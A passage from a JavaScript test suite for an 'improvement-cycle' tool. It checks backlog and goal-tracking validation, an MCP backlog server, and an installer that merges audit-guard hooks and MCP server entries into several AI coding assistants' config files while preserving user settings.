		const summary = buildSummaryData(state, { repoDir: tmp, changedFiles: new Set() });
		assert(ids(summary.topOpen) === '002,001,004,005,003', 'summary dropped an open goal or ranked a met goal');
		const messages = ['next_steps', 'list_open_items'].map((name, id) => JSON.stringify({ jsonrpc: '2.0', method: 'tools/call', id, params: { name } }));
		const out = execFileSync(process.execPath, [path.join(repoRoot, 'scripts/backlog-mcp.mjs')], {
			input: messages.join('\n') + '\n', env: { ...process.env, IC_STATE_DIR: state }, encoding: 'utf8',
		}).trim().split('\n').map((line) => JSON.parse(line).result.structuredContent.items);
		assert(ids(out[0]) === '002,001,004' && ids(out[1]) === expected, 'MCP ordering differs from cycle recommendations');
		assert(data.warnings.length === 0, data.warnings.join('\n'));
		fs.writeFileSync(path.join(state, 'BACKLOG.md'), [
			...rows,
			'| IC-012 | P1 | 5 | Observability & ops | LOST orders! | `b:2`; override: data loss | L | blocked (waiting) | 001 |',
			'| IC-013 | P0 | 9 | Stability | Rounding | b:2; needs investigation; std: none: judgement; goal: none | S | deferred | 001 |',
			'| IC-014 | P0 | 5 | Stability | Lost orders | b:3; override: data loss, needs investigation; std: none: judgement; goal: baseline safety | L | proposed | 001 |',
			'| IC-015 | P1 | 6 | Stability | Lost orders | b:2 | S | done | 001 |',
			'## Archive',
			'| IC-016 | P1 | 6 | Stability | Lost orders | b:2 | S | rejected | 001 |',
		].join('\n'));
		const checked = validateState(state);
		assert(checked.ok && checked.warnings.length === 3 && checked.warnings.some((w) => /IC-012: .*requires P0/.test(w))
			&& checked.warnings.some((w) => /IC-012: possible duplicate of IC-002/.test(w))
			&& checked.warnings.some((w) => /IC-013: judgement P0/.test(w)), `wrong triage warnings: ${checked.warnings}`);
	} finally {
		fs.rmSync(tmp, { recursive: true, force: true });
	}
});

// 6. Skill-smell & per-phase context-budget contract (IC-239)
test('skill-smell-and-context-budget', () => {
	const mainLint = lintSkillDir(path.join(repoRoot, 'skills', 'improvement-cycle'));
	const cgLint = lintSkillDir(path.join(repoRoot, 'skills', 'cyclegoal'));
	assert(mainLint.ok && mainLint.warnings.length === 0, `improvement-cycle lint issues: ${JSON.stringify(mainLint)}`);
	assert(cgLint.ok && cgLint.warnings.length === 0, `cyclegoal lint issues: ${JSON.stringify(cgLint)}`);
});

// 7. Cross-harness --with-guard installer merge & removal contract (IC-235 slice 2)
test('cross-harness-guard-installer', () => {
	const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ic-guard-inst-'));
	try {
		const inst = path.join(repoRoot, 'scripts', 'install.mjs');
		// Pre-populate an existing user hook in .cursor/hooks.json to confirm non-destructive merge
		fs.mkdirSync(path.join(tmp, '.cursor'), { recursive: true });
		const cursorHooks = path.join(tmp, '.cursor', 'hooks.json');
		fs.writeFileSync(cursorHooks, JSON.stringify({ version: 1, hooks: { beforeShellExecution: [{ command: 'echo user-hook' }] } }, null, 2));

		execFileSync(process.execPath, [inst, 'cursor', '--project', tmp, '--with-guard'], { encoding: 'utf8' });
		const merged = JSON.parse(fs.readFileSync(cursorHooks, 'utf8'));
		assert(merged.hooks.beforeShellExecution.length === 2, 'expected user hook preserved alongside guard hook');
		const guardPath = path.join(tmp, '.cursor', 'hooks', 'improvement-cycle-audit-guard.mjs');
		assert(fs.existsSync(guardPath), 'guard script not copied');

		// IC-290: --status reports (+guard) while installed and clears it after --remove
		const stWithGuard = execFileSync(process.execPath, [inst, 'cursor', '--project', tmp, '--status'], { encoding: 'utf8' });
		assert(stWithGuard.includes('installed (+guard)'), `expected installed (+guard) in --status, got: ${stWithGuard}`);

		// IC-260: --update without --with-guard refreshes already-installed guard script
		fs.writeFileSync(guardPath, '// stale guard\n');
		execFileSync(process.execPath, [inst, 'cursor', '--project', tmp, '--update'], { encoding: 'utf8' });
		assert(!fs.readFileSync(guardPath, 'utf8').startsWith('// stale guard'), '--update did not refresh installed guard script');

		execFileSync(process.execPath, [inst, 'cursor', '--project', tmp, '--remove', '--yes', '--with-guard'], { encoding: 'utf8' });
		const stNoGuard = execFileSync(process.execPath, [inst, 'cursor', '--project', tmp, '--status'], { encoding: 'utf8' });
		assert(!stNoGuard.includes('+guard'), `expected +guard cleared after remove, got: ${stNoGuard}`);
		const cleaned = JSON.parse(fs.readFileSync(cursorHooks, 'utf8'));
		assert(cleaned.hooks.beforeShellExecution.length === 1 && cleaned.hooks.beforeShellExecution[0].command === 'echo user-hook', 'remove --with-guard must preserve user hooks');
		assert(!fs.existsSync(path.join(tmp, '.cursor', 'hooks', 'improvement-cycle-audit-guard.mjs')), 'guard script not removed');

		// IC-263: --link --with-guard must not crash on Windows file-symlink EPERM, and invalid hook JSON must fail before skill writes
		const lnkGuard = spawnSync(process.execPath, [inst, 'cursor', '--project', tmp, '--link', '--with-guard'], { encoding: 'utf8' });
		assert(lnkGuard.status === 0 && fs.existsSync(guardPath), `--link --with-guard failed: ${lnkGuard.stderr}`);
		const badDir = path.join(tmp, 'bad-json');
		fs.mkdirSync(path.join(badDir, '.cursor'), { recursive: true });
		fs.writeFileSync(path.join(badDir, '.cursor', 'hooks.json'), '{not-json');
		const badRes = spawnSync(process.execPath, [inst, 'cursor', '--project', badDir, '--with-guard'], { encoding: 'utf8' });
		assert(badRes.status === 1 && !fs.existsSync(path.join(badDir, '.agents', 'skills', 'improvement-cycle')), 'invalid hook JSON must fail before writing skills');

		// IC-283: array data.hooks must be rejected on install, and corrupt hook JSON must fail before deleting skills on --remove
		const arrDir = path.join(tmp, 'arr-hooks');
		fs.mkdirSync(path.join(arrDir, '.cursor'), { recursive: true });
		fs.writeFileSync(path.join(arrDir, '.cursor', 'hooks.json'), JSON.stringify({ version: 1, hooks: [] }));
		const arrRes = spawnSync(process.execPath, [inst, 'cursor', '--project', arrDir, '--with-guard'], { encoding: 'utf8' });
		assert(arrRes.status === 1 && arrRes.stderr.includes('hooks must be object') && !fs.existsSync(path.join(arrDir, '.agents', 'skills', 'improvement-cycle')), `array data.hooks should fail cleanly, got ${arrRes.status}: ${arrRes.stderr}`);

		const rmBadDir = path.join(tmp, 'rm-bad-json');
		fs.mkdirSync(rmBadDir, { recursive: true });
		assert(spawnSync(process.execPath, [inst, 'cursor', '--project', rmBadDir, '--with-guard'], { encoding: 'utf8' }).status === 0, 'setup for IC-283 --remove failed');
		fs.writeFileSync(path.join(rmBadDir, '.cursor', 'hooks.json'), '{bad');
		const rmBadRes = spawnSync(process.execPath, [inst, 'cursor', '--project', rmBadDir, '--remove', '--yes', '--with-guard'], { encoding: 'utf8' });
		assert(rmBadRes.status === 1 && fs.existsSync(path.join(rmBadDir, '.agents', 'skills', 'improvement-cycle', 'SKILL.md')), '--remove must validate guard JSON before deleting skills');

		// IC-297: --update --with-guard must not write guards on uninstalled dir, and --remove without --with-guard cleans existing guard
		const emptyUpd = path.join(tmp, 'empty-upd');
		fs.mkdirSync(emptyUpd, { recursive: true });
		const emptyRes = spawnSync(process.execPath, [inst, 'all', '--project', emptyUpd, '--update', '--with-guard'], { encoding: 'utf8' });
		assert(emptyRes.status === 0 && !fs.existsSync(path.join(emptyUpd, '.cursor', 'hooks.json')) && !fs.existsSync(path.join(emptyUpd, '.codex', 'hooks.json')), '--update --with-guard must not create guards for uninstalled harnesses');

		const orphanDir = path.join(tmp, 'orphan-rm');
		fs.mkdirSync(path.join(orphanDir, '.cursor'), { recursive: true });
		const orphanHooks = path.join(orphanDir, '.cursor', 'hooks.json');
		fs.writeFileSync(orphanHooks, JSON.stringify({ version: 1, hooks: { beforeShellExecution: [{ command: 'echo keep' }] } }));
		assert(spawnSync(process.execPath, [inst, 'cursor', '--project', orphanDir, '--with-guard'], { encoding: 'utf8' }).status === 0, 'setup for IC-297 --remove failed');
		const plainRm = spawnSync(process.execPath, [inst, 'cursor', '--project', orphanDir, '--remove', '--yes'], { encoding: 'utf8' });
		assert(plainRm.status === 0 && !fs.existsSync(path.join(orphanDir, '.cursor', 'hooks', 'improvement-cycle-audit-guard.mjs')), '--remove without --with-guard must still remove installed guard script');
		const orphanAfter = JSON.parse(fs.readFileSync(orphanHooks, 'utf8'));
		assert(orphanAfter.hooks.beforeShellExecution.length === 1 && orphanAfter.hooks.beforeShellExecution[0].command === 'echo keep', '--remove must clean guard entry while preserving user hooks');

		// IC-296: Nested guard hook format (gemini, codex, copilot --project and copilot --user)
		const gemDir = path.join(tmp, 'gem-nested');
		fs.mkdirSync(path.join(gemDir, '.gemini'), { recursive: true });
		const gemCfg = path.join(gemDir, '.gemini', 'settings.json');
		const gemUserEntry = { matcher: 'Bash', hooks: [{ type: 'command', command: 'echo user-gem' }] };
		fs.writeFileSync(gemCfg, JSON.stringify({ theme: 'dark', hooks: { BeforeTool: [gemUserEntry] } }));
		execFileSync(process.execPath, [inst, 'gemini', '--project', gemDir, '--with-guard'], { encoding: 'utf8' });
		const gemMerged = JSON.parse(fs.readFileSync(gemCfg, 'utf8'));
		assert(gemMerged.theme === 'dark' && gemMerged.hooks.BeforeTool.length === 2 && gemMerged.hooks.BeforeTool[1].matcher === '.*' && gemMerged.hooks.BeforeTool[1].hooks[0].command.includes('improvement-cycle-audit-guard.mjs'), 'gemini nested BeforeTool merge failed');
		const gemSt = execFileSync(process.execPath, [inst, 'gemini', '--project', gemDir, '--status'], { encoding: 'utf8' });
		assert(gemSt.includes('installed (+guard)'), `expected gemini --status (+guard), got: ${gemSt}`);
		execFileSync(process.execPath, [inst, 'gemini', '--project', gemDir, '--remove', '--yes'], { encoding: 'utf8' });
		const gemAfter = JSON.parse(fs.readFileSync(gemCfg, 'utf8'));
		assert(gemAfter.hooks.BeforeTool.length === 1 && gemAfter.hooks.BeforeTool[0].hooks[0].command === 'echo user-gem', 'gemini --remove must preserve user hook');
		assert(!fs.existsSync(path.join(gemDir, '.gemini', 'hooks', 'improvement-cycle-audit-guard.mjs')), 'gemini guard script not removed');

		const codexDir = path.join(tmp, 'codex-nested');
		fs.mkdirSync(codexDir, { recursive: true });
		execFileSync(process.execPath, [inst, 'codex', '--project', codexDir, '--with-guard'], { encoding: 'utf8' });
		const codexMerged = JSON.parse(fs.readFileSync(path.join(codexDir, '.codex', 'hooks.json'), 'utf8'));
		assert(codexMerged.hooks.PreToolUse.length === 1 && codexMerged.hooks.PreToolUse[0].hooks[0].command.includes('improvement-cycle-audit-guard.mjs'), 'codex PreToolUse guard missing');
		assert(execFileSync(process.execPath, [inst, 'codex', '--project', codexDir, '--status'], { encoding: 'utf8' }).includes('installed (+guard)'), 'codex --status missing (+guard)');

		const copProjDir = path.join(tmp, 'copilot-proj');
		fs.mkdirSync(copProjDir, { recursive: true });
		execFileSync(process.execPath, [inst, 'copilot', '--project', copProjDir, '--with-guard'], { encoding: 'utf8' });
		const copProjCfg = JSON.parse(fs.readFileSync(path.join(copProjDir, '.github', 'hooks', 'improvement-cycle-guard.json'), 'utf8'));
		assert(copProjCfg.hooks.preToolUse.length === 1 && fs.existsSync(path.join(copProjDir, '.github', 'hooks', 'improvement-cycle-audit-guard.mjs')), 'copilot --project guard missing');

		const copHome = path.join(tmp, 'copilot-home');
		fs.mkdirSync(copHome, { recursive: true });
		const copEnv = { ...process.env, HOME: copHome, USERPROFILE: copHome };
		execFileSync(process.execPath, [inst, 'copilot', '--user', '--with-guard'], { encoding: 'utf8', env: copEnv });
		const copUserCfgPath = path.join(copHome, '.copilot', 'hooks', 'improvement-cycle-guard.json');
		const copUserScript = path.join(copHome, '.copilot', 'hooks', 'improvement-cycle-audit-guard.mjs');
		const copUserCfg = JSON.parse(fs.readFileSync(copUserCfgPath, 'utf8'));
		assert(copUserCfg.hooks.preToolUse.length === 1 && fs.existsSync(copUserScript), 'copilot --user guard missing');
		execFileSync(process.execPath, [inst, 'copilot', '--user', '--remove', '--yes'], { encoding: 'utf8', env: copEnv });
		assert(!fs.existsSync(copUserScript), 'copilot --user guard script not removed');
	} finally {
		fs.rmSync(tmp, { recursive: true, force: true });
	}
});

// 8. Utility script selftest suite (IC-245)
await testAsync('utility-script-selftests', async () => {
	// Run parallel execFileAsync calls together here to avoid spawnSync interleaving on macOS Node 18.
	const utilitySelftestCases = [
		['scripts/cycle-state.mjs', 'cycle-state selftest OK'],
		['scripts/cycle-outcomes.mjs', 'cycle-outcomes selftest OK'],
		['hooks/next-step.mjs', 'next-step selftest OK'],
		['scripts/check-diff-budget.mjs', 'check-diff-budget selftest OK'],
		['scripts/fingerprint-backlog.mjs', 'fingerprint-backlog selftest OK'],
		['scripts/prove-guard.mjs', 'prove-guard selftest OK'],
		['scripts/sarif-bridge.mjs', 'sarif-bridge selftest OK'],
		['evals/run-live-benchmark.mjs', 'run-live-benchmark selftest OK'],
		['evals/research-benchmark.mjs', 'research-benchmark selftest OK'],
	];
	await Promise.all(utilitySelftestCases.map(async ([rel, expected]) => {
		const { stdout } = await execFileAsync(process.execPath, [path.join(repoRoot, rel), '--selftest'], { encoding: 'utf8', timeout: 60000 });
		assert(stdout.includes(expected), `${rel} --selftest unexpected output: ${stdout}`);
	}));
});

// 9. Goal-partner unmet -> partial -> met target-tracking lifecycle across cycle-state & MCP (IC-326)
test('goal-partner-target-lifecycle', () => {
	const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ic-behav-goals-'));
	try {
		const stateDir = path.join(tmp, 'docs', 'improvement');
		fs.mkdirSync(path.join(stateDir, 'cycles'), { recursive: true });
		fs.writeFileSync(path.join(stateDir, 'cycles', '001-2026-12-27.md'), '# Improvement Cycle 001\n');
		const mkBacklog = (st1, st2) => [
			'# Improvement Backlog',
			'| ID | Pri | Score | Dimension | Title | Evidence | Effort | Status | Cycle |',
			'|----|-----|-------|-----------|-------|----------|--------|--------|-------|',
			`| IC-010 | P1 | 6.0 | Security | Fix auth check | auth.js:10; std: CWE-862; goal: G1: auth check | S | ${st1} | 001 |`,
			`| IC-011 | P1 | 4.0 | New features | Add export command | cli.js:20; std: none: judgement; goal: G2: export cmd | S | ${st2} | 001 |`,
		].join('\n');
		const mkGoals = (s1, e1, s2, e2) => [
			'# Project goals',
			'- Status: confirmed',
			'## Targets',
			'| ID | Target | Kind | Verify / Signal | Status | Evidence |',
			'|----|--------|------|-----------------|--------|----------|',
			`| G1 | Enforce auth middleware | quality | auth tests pass | ${s1} | ${e1} |`,
			`| G2 | Ship export CLI | capability | export --selftest OK | ${s2} | ${e2} |`,
			'## History',
			'| Date | Cycle | Field | Old | New |',
			'|------|-------|-------|-----|-----|',
		].join('\n');

		const csScript = path.join(repoRoot, 'scripts', 'cycle-state.mjs');
		const mcpScript = path.join(repoRoot, 'scripts', 'backlog-mcp.mjs');
		const runCs = (args) => execFileSync(process.execPath, [csScript, ...args, '--state', stateDir], { encoding: 'utf8' });
		const readMcpGoals = () => {
			const res = execFileSync(process.execPath, [mcpScript], {
				input: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'next_steps', arguments: {} } }) + '\n',
				env: { ...process.env, IC_STATE_DIR: stateDir },
				encoding: 'utf8',
			});
			return JSON.parse(res.trim()).result.structuredContent.goals;
		};

		// Stage 1: both unmet
		fs.writeFileSync(path.join(stateDir, 'BACKLOG.md'), mkBacklog('proposed', 'proposed'));
		fs.writeFileSync(path.join(stateDir, 'GOALS.md'), mkGoals('unmet', 'pending', 'unmet', 'pending'));
		assert(runCs(['validate']).includes('targets 0/2 met (2 open)'), 'stage 1 validate mismatch');
		let gJson = JSON.parse(runCs(['goals', '--json']));
		assert(gJson.unmet === 2 && gJson.partial === 0 && gJson.met === 0 && gJson.openTargets.length === 2, 'stage 1 goals --json mismatch');
		assert(readMcpGoals().unmet === 2 && readMcpGoals().openTargets.length === 2, 'stage 1 MCP next_steps mismatch');

		// Stage 2: G1 partial, G2 unmet
		fs.writeFileSync(path.join(stateDir, 'BACKLOG.md'), mkBacklog('done', 'proposed'));
		fs.writeFileSync(path.join(stateDir, 'GOALS.md'), mkGoals('partial', 'IC-010 committed; unit tests remain', 'unmet', 'pending'));
		gJson = JSON.parse(runCs(['goals', '--json']));
		assert(gJson.partial === 1 && gJson.unmet === 1 && gJson.met === 0 && gJson.openTargets.length === 2, 'stage 2 partial mismatch');
		assert(readMcpGoals().partial === 1, 'stage 2 MCP next_steps mismatch');

		// Stage 3: both met
		fs.writeFileSync(path.join(stateDir, 'BACKLOG.md'), mkBacklog('done', 'done'));
		fs.writeFileSync(path.join(stateDir, 'GOALS.md'), mkGoals('met', 'cycle 001: all guards pass', 'met', 'cycle 001: selftest OK'));
		assert(runCs(['validate']).includes('targets 2/2 met (0 open)'), 'stage 3 met validate mismatch');
		gJson = JSON.parse(runCs(['goals', '--json']));
		assert(gJson.met === 2 && gJson.partial === 0 && gJson.unmet === 0 && gJson.openTargets.length === 0, 'stage 3 met goals --json mismatch');
		const mcpFinal = readMcpGoals();
		assert(mcpFinal.met === 2 && mcpFinal.openTargets.length === 0, 'stage 3 MCP next_steps mismatch');
	} finally {
		fs.rmSync(tmp, { recursive: true, force: true });
	}
});

// 10. Opt-in cross-harness --with-mcp registration & --doctor live check (IC-339)
test('cross-harness-mcp-installer', () => {
	const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ic-behav-mcp-inst-'));
	try {
		const inst = path.join(repoRoot, 'scripts', 'install.mjs');
		const proj = path.join(tmp, 'proj');
		const fakeHome = path.join(tmp, 'home');
		fs.mkdirSync(path.join(proj, '.gemini'), { recursive: true });
		fs.mkdirSync(path.join(proj, '.cursor'), { recursive: true });
		fs.mkdirSync(path.join(proj, '.vscode'), { recursive: true });
		fs.mkdirSync(fakeHome, { recursive: true });
		let noShPath = '';
		if (process.platform === 'win32') {
			const gitLine = execFileSync('where.exe', ['git'], { encoding: 'utf8' }).trim().split(/\r?\n/)[0];
			noShPath = `${path.dirname(gitLine)};${path.join(process.env.SystemRoot || 'C:\\Windows', 'System32')}`;
		} else {
			const fakeBin = path.join(tmp, 'bin');
			fs.mkdirSync(fakeBin, { recursive: true });
			for (const cmd of ['git']) {
				const found = execFileSync('which', [cmd], { encoding: 'utf8' }).trim().split(/\r?\n/)[0];
				fs.symlinkSync(found, path.join(fakeBin, cmd));
			}
			noShPath = fakeBin;
		}
		const noShEnv = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome, PATH: noShPath };
		const runNoSh = (args) => spawnSync(process.execPath, [inst, ...args], { encoding: 'utf8', env: noShEnv });

		// Pre-existing user settings + unrelated MCP servers must stay intact
		const gemCfgPath = path.join(proj, '.gemini', 'settings.json');
		fs.writeFileSync(gemCfgPath, JSON.stringify({ theme: 'dark', mcpServers: { userSrv: { command: 'echo', args: ['hi'] } } }));
		fs.writeFileSync(path.join(proj, '.cursor', 'mcp.json'), JSON.stringify({ mcpServers: { existingCursor: { command: 'npx', args: ['-y', 'tool'] } } }));

		// Dry run writes nothing
		const dr = runNoSh(['gemini', '--project', proj, '--with-mcp', '--dry-run']);
		assert(dr.status === 0 && dr.stdout.includes('would configure mcp (gemini)'), `dry-run missing mcp message: ${dr.stdout}`);
		assert(!JSON.parse(fs.readFileSync(gemCfgPath, 'utf8')).mcpServers['improvement-backlog'], 'dry-run modified gemini MCP config');

		// Gemini coexists safely with --with-guard AND --with-mcp in shared .gemini/settings.json
		const gemRes = runNoSh(['gemini', '--project', proj, '--with-guard', '--with-mcp']);
		assert(gemRes.status === 0, `gemini --with-guard --with-mcp failed: ${gemRes.stderr}`);
		const gemData = JSON.parse(fs.readFileSync(gemCfgPath, 'utf8'));
		assert(gemData.theme === 'dark' && gemData.mcpServers.userSrv.command === 'echo', 'gemini user settings lost');
		assert(gemData.hooks?.BeforeTool?.length === 1 && gemData.mcpServers['improvement-backlog']?.command === 'node', 'gemini guard+mcp coexistence failed');
		assert(gemData.mcpServers['improvement-backlog']?.env?.IC_STATE_DIR?.endsWith(path.join('docs', 'improvement')), 'gemini missing IC_STATE_DIR env');

		// Cursor (.mcpServers), Claude (.mcp.json), Copilot (.vscode/mcp.json servers + type stdio)
		assert(runNoSh(['cursor', '--project', proj, '--with-mcp']).status === 0, 'cursor --with-mcp failed');
		const curData = JSON.parse(fs.readFileSync(path.join(proj, '.cursor', 'mcp.json'), 'utf8'));
		assert(curData.mcpServers.existingCursor.command === 'npx' && curData.mcpServers['improvement-backlog'].command === 'node', 'cursor mcp merge failed');

		assert(runNoSh(['claude', '--project', proj, '--with-mcp']).status === 0, 'claude --with-mcp failed');
		const clData = JSON.parse(fs.readFileSync(path.join(proj, '.mcp.json'), 'utf8'));
		assert(clData.mcpServers['improvement-backlog'].command === 'node', 'claude .mcp.json failed');

		assert(runNoSh(['copilot', '--project', proj, '--with-mcp']).status === 0, 'copilot --with-mcp failed');
		const copData = JSON.parse(fs.readFileSync(path.join(proj, '.vscode', 'mcp.json'), 'utf8'));
		assert(copData.servers['improvement-backlog'].type === 'stdio' && copData.servers['improvement-backlog'].command === 'node', 'copilot .vscode/mcp.json failed');

		// --status shows (+guard, +mcp) and --doctor reports registeredHarnesses without sh
		const stGem = runNoSh(['gemini', '--project', proj, '--status']);
		assert(stGem.status === 0 && stGem.stdout.includes('(+guard, +mcp)'), `expected (+guard, +mcp) in status, got: ${stGem.stdout}`);
		const doc = runNoSh(['--doctor', '--project', proj, '--json']);
		assert(doc.status === 0, `doctor failed: ${doc.stderr} ${doc.stdout}`);
		const docJson = JSON.parse(doc.stdout);
		assert(
			docJson.ok === true
			&& docJson.prereqs?.sh?.status === 'advisory'
			&& ['claude', 'cursor', 'gemini', 'copilot'].every((h) => docJson.mcp?.registeredHarnesses?.includes(h)),
			`doctor unexpected MCP/sh output: ${doc.stdout}`,
		);
		const curDoc = runNoSh(['cursor', '--project', proj, '--status']);
		assert(curDoc.status === 0 && curDoc.stdout.includes('(+mcp)'), `cursor status missing (+mcp): ${curDoc.stdout}`);

		// Unrelated JSONC (no improvement-backlog) leaves --doctor healthy; corrupt entry mentioning us fails --doctor
		const jsoncProj = path.join(tmp, 'jsonc-proj');
		fs.mkdirSync(path.join(jsoncProj, '.vscode'), { recursive: true });
		fs.writeFileSync(path.join(jsoncProj, '.vscode', 'mcp.json'), '// VS Code comment\n{ "servers": {} }\n');
		const jsoncDoc = runNoSh(['--doctor', '--project', jsoncProj, '--json']);
		assert(jsoncDoc.status === 0 && JSON.parse(jsoncDoc.stdout).ok === true, `unrelated JSONC must not fail doctor: ${jsoncDoc.stdout}`);

		// Bad MCP JSON fails before installing skills AND fails --doctor when mentioning improvement-backlog
		const badDir = path.join(tmp, 'bad-mcp');
		fs.mkdirSync(path.join(badDir, '.cursor'), { recursive: true });
		fs.writeFileSync(path.join(badDir, '.cursor', 'mcp.json'), JSON.stringify({ mcpServers: [] }));
		const badRes = runNoSh(['cursor', '--project', badDir, '--with-mcp']);
		assert(badRes.status === 1 && badRes.stderr.includes('mcpServers must be object') && !fs.existsSync(path.join(badDir, '.agents', 'skills', 'improvement-cycle')), 'corrupt MCP config must fail before skill write');
		fs.writeFileSync(path.join(badDir, '.cursor', 'mcp.json'), '{ "mcpServers": { "improvement-backlog": "bad"');
		const badDoc = runNoSh(['--doctor', '--project', badDir, '--json']);
		const badDocJson = JSON.parse(badDoc.stdout);
		assert(badDoc.status === 1 && badDocJson.ok === false, `corrupt MCP config mentioning improvement-backlog must fail doctor: ${badDoc.stdout}`);
		assert(badDocJson.mcp?.invalidHarnesses?.includes('cursor') && badDocJson.mcp?.invalidConfigs?.some((x) => x.harness === 'cursor' && x.configPath.endsWith(path.join('.cursor', 'mcp.json'))), `IC-351: invalid MCP JSON report missing cursor details: ${badDoc.stdout}`);
		const badDocText = runNoSh(['--doctor', '--project', badDir]);
		assert(badDocText.status === 1 && badDocText.stdout.includes('invalid=cursor') && badDocText.stdout.includes('mcp.json'), `IC-351: invalid MCP text report missing cursor config path: ${badDocText.stdout}`);

		// --remove --yes cleans our entry while keeping unrelated user MCP servers intact
		const rmRes = runNoSh(['gemini', '--project', proj, '--remove', '--yes', '--with-mcp']);
		assert(rmRes.status === 0, `gemini --remove --with-mcp failed: ${rmRes.stderr}`);
		const gemAfter = JSON.parse(fs.readFileSync(gemCfgPath, 'utf8'));
		assert(!gemAfter.mcpServers['improvement-backlog'] && gemAfter.mcpServers.userSrv.command === 'echo' && !gemAfter.hooks?.BeforeTool?.length, 'gemini remove corrupted user settings');

		// IC-355: writeJsonAtomic preserves existing 0600 permissions and restricts new --user configs to 0600
		const userClaudeCfg = path.join(fakeHome, '.claude.json');
		fs.writeFileSync(userClaudeCfg, JSON.stringify({ existingUser: 1 }));
		if (process.platform !== 'win32') fs.chmodSync(userClaudeCfg, 0o600);
		assert(runNoSh(['claude', '--user', '--with-mcp']).status === 0, 'claude --user --with-mcp failed');
		const userClaudeAfter = JSON.parse(fs.readFileSync(userClaudeCfg, 'utf8'));
		assert(userClaudeAfter.existingUser === 1 && userClaudeAfter.mcpServers['improvement-backlog']?.command === 'node', 'claude --user MCP merge failed');
		assert(runNoSh(['cursor', '--user', '--with-mcp']).status === 0, 'cursor --user --with-mcp failed');
		const userCursorCfg = path.join(fakeHome, '.cursor', 'mcp.json');
		assert(fs.existsSync(userCursorCfg), 'cursor --user MCP config missing');
		if (process.platform !== 'win32') {
			assert((fs.statSync(userClaudeCfg).mode & 0o777) === 0o600, `expected 0600 preserved on ~/.claude.json, got ${(fs.statSync(userClaudeCfg).mode & 0o777).toString(8)}`);
			assert((fs.statSync(userCursorCfg).mode & 0o077) === 0, `expected private 0600 on new user MCP config, got ${(fs.statSync(userCursorCfg).mode & 0o777).toString(8)}`);
		}

		// IC-361: Explicit unsupported harness warns clearly for --with-mcp and --with-guard
		const badMcpNotice = runNoSh(['codex', '--project', proj, '--with-mcp', '--dry-run']);
		assert(badMcpNotice.status === 0 && badMcpNotice.stderr.includes("--with-mcp is not supported for 'codex'"), `IC-361 codex --with-mcp notice missing: ${badMcpNotice.stderr}`);
		const badGuardNotice = runNoSh(['claude', '--project', proj, '--with-guard', '--dry-run']);
		assert(badGuardNotice.status === 0 && badGuardNotice.stderr.includes("--with-guard is not supported for 'claude'"), `IC-361 claude --with-guard notice missing: ${badGuardNotice.stderr}`);
		const allMcpDry = runNoSh(['all', '--project', proj, '--with-mcp', '--dry-run']);
		assert(allMcpDry.status === 0 && !allMcpDry.stderr.includes('not supported'), `IC-361 all --with-mcp should not warn unsupported: ${allMcpDry.stderr}`);

		// IC-356: --user --with-mcp (all 4 harnesses), --update MCP refresh, implicit --remove, and valid-JSON malformed +mcp? checks
		const userHome = path.join(tmp, 'user-mcp-home');
		fs.mkdirSync(userHome, { recursive: true });
		const userEnv = { ...noShEnv, HOME: userHome, USERPROFILE: userHome };
		const runUser = (args) => spawnSync(process.execPath, [inst, ...args], { encoding: 'utf8', env: userEnv });
		for (const h of ['claude', 'cursor', 'gemini', 'copilot']) {
			const ur = runUser([h, '--user', '--with-mcp']);
			assert(ur.status === 0, `IC-356 ${h} --user --with-mcp failed: ${ur.stderr}`);
		}
		const uCl = JSON.parse(fs.readFileSync(path.join(userHome, '.claude.json'), 'utf8')).mcpServers['improvement-backlog'];
		const uCur = JSON.parse(fs.readFileSync(path.join(userHome, '.cursor', 'mcp.json'), 'utf8')).mcpServers['improvement-backlog'];
		const uGem = JSON.parse(fs.readFileSync(path.join(userHome, '.gemini', 'settings.json'), 'utf8')).mcpServers['improvement-backlog'];
		const uCopRaw = JSON.parse(fs.readFileSync(path.join(userHome, '.copilot', 'mcp-config.json'), 'utf8'));
		const uCop = uCopRaw.mcpServers['improvement-backlog'];
		assert(uCl.command === 'node' && !uCl.env && uCur.command === 'node' && !uCur.env && uGem.command === 'node' && !uGem.env, 'IC-356 claude/cursor/gemini --user MCP mismatch');
		assert(uCop.command === 'node' && !uCop.env && !Object.hasOwn(uCop, 'type') && !uCopRaw.servers, 'IC-356 copilot --user MCP schema mismatch');
		const uDoc = runUser(['--doctor', '--user', '--json']);
		const uDocJson = JSON.parse(uDoc.stdout);
		assert(uDoc.status === 0 && uDocJson.ok === true && ['claude', 'cursor', 'gemini', 'copilot'].every((h) => uDocJson.mcp?.registeredHarnesses?.includes(h)), `IC-356 --doctor --user failed: ${uDoc.stdout}`);

		// --update without --with-mcp refreshes stale backlog-mcp.mjs path in project .cursor/mcp.json
		const projCurMcp = path.join(proj, '.cursor', 'mcp.json');
		const staleCur = JSON.parse(fs.readFileSync(projCurMcp, 'utf8'));
		staleCur.mcpServers['improvement-backlog'].args = ['/stale/path/backlog-mcp.mjs'];
		fs.writeFileSync(projCurMcp, JSON.stringify(staleCur, null, 2));
		assert(runNoSh(['cursor', '--project', proj, '--update']).status === 0, 'IC-356 --update failed');
		const refreshedCur = JSON.parse(fs.readFileSync(projCurMcp, 'utf8'));
		assert(refreshedCur.mcpServers['improvement-backlog'].args[0].endsWith(path.join('scripts', 'backlog-mcp.mjs')) && refreshedCur.mcpServers.existingCursor.command === 'npx', 'IC-356 --update did not refresh stale MCP path');

		// Implicit --remove --yes (without --with-mcp) cleans project and user MCP configs safely
		assert(runNoSh(['cursor', '--project', proj, '--remove', '--yes']).status === 0, 'IC-356 implicit project --remove failed');
		const projCurAfterRm = JSON.parse(fs.readFileSync(projCurMcp, 'utf8'));
		assert(!projCurAfterRm.mcpServers['improvement-backlog'] && projCurAfterRm.mcpServers.existingCursor.command === 'npx', 'IC-356 implicit project --remove corrupted config');
		assert(runUser(['copilot', '--user', '--remove', '--yes']).status === 0, 'IC-356 implicit user --remove failed');
		assert(!JSON.parse(fs.readFileSync(path.join(userHome, '.copilot', 'mcp-config.json'), 'utf8')).mcpServers['improvement-backlog'], 'IC-356 implicit copilot --user --remove failed');

		// Valid-JSON malformed +mcp? entries report (+mcp?) in --status and fail --doctor naming cursor
		const malDir = path.join(tmp, 'malformed-valid-json-mcp');
		fs.mkdirSync(path.join(malDir, '.cursor'), { recursive: true });
